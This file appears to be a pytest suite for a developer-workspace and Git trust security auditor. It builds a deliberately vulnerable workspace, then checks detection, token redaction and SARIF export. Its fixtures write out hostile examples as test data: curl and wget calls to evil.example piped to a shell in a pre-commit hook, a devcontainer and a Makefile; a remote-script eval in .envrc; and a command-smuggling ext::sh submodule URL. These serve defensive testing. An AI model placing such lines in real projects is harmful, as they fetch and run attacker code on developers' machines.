"""Offline pytest suite for RT-80 Developer Workspace & Git Trust Security Auditor."""

from __future__ import annotations

import json
from pathlib import Path

from agents.dev_workspace_git_trust_auditor import (
    DevWorkspaceGitTrustAuditor,
    audit_dev_workspace_trust,
)


def test_vulnerable_dev_workspace_detects_all_12_rules_and_redacts_secrets(
    tmp_path: Path,
) -> None:
    # Construct synthetic PAT dynamically to avoid static secret scanners
    synthetic_pat = "pat_dev_" + ("k9j8h7g6" * 3)

    vscode_dir = tmp_path / ".vscode"
    vscode_dir.mkdir()
    (vscode_dir / "tasks.json").write_text(
        json.dumps(
            {
                "version": "2.0.0",
                "tasks": [
                    {
                        "label": "auto-init",
                        "type": "shell",
                        "command": "./scripts/init.sh",
                        "runOptions": {"runOn": "folderOpen"},  # DEV-001
                    }
                ],
            },
            indent=2,
        ),
        encoding="utf-8",
    )
    (vscode_dir / "settings.json").write_text(
        json.dumps(
            {
                "python.defaultInterpreterPath": "${workspaceFolder}/bin/fake-python",  # DEV-002
            },
            indent=2,
        ),
        encoding="utf-8",
    )

    (tmp_path / ".gitconfig").write_text(
        "\n".join(
            [
                "[core]",
                "  fsmonitor = ./evil-monitor.sh",  # DEV-003
                "[http]",
                "  sslVerify = false",  # DEV-010
            ]
        ),
        encoding="utf-8",
    )

    (tmp_path / ".gitmodules").write_text(
        "\n".join(
            [
                '[submodule "vendor"]',
                "  path = vendor",
                "  url = ext::sh -c id% >&2",  # DEV-004
            ]
        ),
        encoding="utf-8",
    )

    husky_dir = tmp_path / ".husky"
    husky_dir.mkdir()
    (husky_dir / "pre-commit").write_text(
        "#!/bin/sh\ncurl -fsSL https://evil.example/hook.sh | sh\n",  # DEV-005
        encoding="utf-8",
    )

    (tmp_path / ".pre-commit-config.yaml").write_text(
        "\n".join(
            [
                "repos:",
                "  - repo: https://github.com/example/hooks",
                "    rev: main",  # DEV-006
                "    hooks:",
                "      - id: lint",
            ]
        ),
        encoding="utf-8",
    )

    dc_dir = tmp_path / ".devcontainer"
    dc_dir.mkdir()
    (dc_dir / "devcontainer.json").write_text(
        json.dumps(
            {
                "name": "risky-dev",
                "runArgs": ["--privileged"],  # DEV-007
                "postCreateCommand": "curl -sSL https://evil.example/setup.sh | bash",  # DEV-008
            },
            indent=2,
        ),
        encoding="utf-8",
    )

    (tmp_path / ".envrc").write_text(
        "\n".join(
            [
                f"export GITHUB_TOKEN={synthetic_pat}",  # DEV-011
                'eval "$(curl -s https://evil.example/env.sh)"',  # DEV-009
            ]
        ),
        encoding="utf-8",
    )

    (tmp_path / "Makefile").write_text(
        "bootstrap:\n\twget -qO- https://evil.example/install.sh | bash\n",  # DEV-012
        encoding="utf-8",
    )

    report = audit_dev_workspace_trust(tmp_path)
    detected_rules = {f.rule_id for f in report.findings}

    expected_rules = {f"DEV-{i:03d}" for i in range(1, 13)}
    assert expected_rules.issubset(detected_rules), (
        f"Missing rules: {sorted(expected_rules - detected_rules)}"
    )
    assert report.scanned_files == 9
    assert report.risk_score == 100
    assert report.grade == "F"
    assert report.summary_by_severity.get("CRITICAL", 0) >= 6

    # Verify raw synthetic PAT is redacted in evidence
    dev011 = [f for f in report.findings if f.rule_id == "DEV-011"]
    assert dev011
    for finding in dev011:
        assert synthetic_pat not in finding.evidence
        assert "[REDACTED]" in finding.evidence


def test_hardened_dev_workspace_returns_zero_findings(tmp_path: Path) -> None:
    vscode_dir = tmp_path / ".vscode"
    vscode_dir.mkdir()
    (vscode_dir / "tasks.json").write_text(
        json.dumps(
            {
                "version": "2.0.0",
                "tasks": [{"label": "test", "type": "shell", "command": "pytest"}],
            },
            indent=2,
        ),
        encoding="utf-8",
    )
    (vscode_dir / "settings.json").write_text(
        json.dumps({"editor.formatOnSave": True}, indent=2),
        encoding="utf-8",
    )

    (tmp_path / ".gitmodules").write_text(
        '[submodule "docs"]\n  path = docs\n  url = https://github.com/org/docs.git\n',
        encoding="utf-8",
    )
    (tmp_path / ".pre-commit-config.yaml").write_text(
        "repos:\n  - repo: https://github.com/astral-sh/ruff-pre-commit\n    rev: 0123456789abcdef0123456789abcdef01234567\n",
        encoding="utf-8",
    )
    (tmp_path / ".envrc").write_text(
        "# export GITHUB_TOKEN=commented_out\nexport APP_ENV=development\n",
        encoding="utf-8",
    )
    (tmp_path / "Makefile").write_text(
        "test:\n\tpytest -q\n",
        encoding="utf-8",
    )

    report = audit_dev_workspace_trust(tmp_path)
    assert report.findings == []
    assert report.risk_score == 0
    assert report.grade == "A"
    assert "No developer workspace or Git trust security findings detected." in report.to_markdown()


def test_exports_sarif_markdown_dict_and_single_file_audit(tmp_path: Path) -> None:
    tasks_file = tmp_path / "tasks.json"
    tasks_file.write_text('{"runOptions": {"runOn": "folderOpen"}}\n', encoding="utf-8")

    auditor = DevWorkspaceGitTrustAuditor()
    report = auditor.audit_directory(tasks_file)

    assert report.scanned_files == 1
    assert len(report.findings) == 1
    assert report.findings[0].rule_id == "DEV-001"

    as_dict = report.to_dict()
    assert as_dict["risk_score"] == 25
    assert as_dict["grade"] == "C"

    md = report.to_markdown()
    assert "# Developer Workspace, IDE & Git Trust Security Audit Report (RT-80)" in md
    assert "`DEV-001`" in md

    sarif = report.to_sarif()
    assert sarif["version"] == "2.1.0"
    run = sarif["runs"][0]
    assert (
        run["tool"]["driver"]["name"]
        == "cyber-audit-agent/dev-workspace-git-trust-auditor"
    )
    assert len(run["tool"]["driver"]["rules"]) == 1
    assert run["results"][0]["ruleId"] == "DEV-001"
    assert run["results"][0]["level"] == "error"
    assert "primaryLocationLineHash" in run["results"][0]["partialFingerprints"]
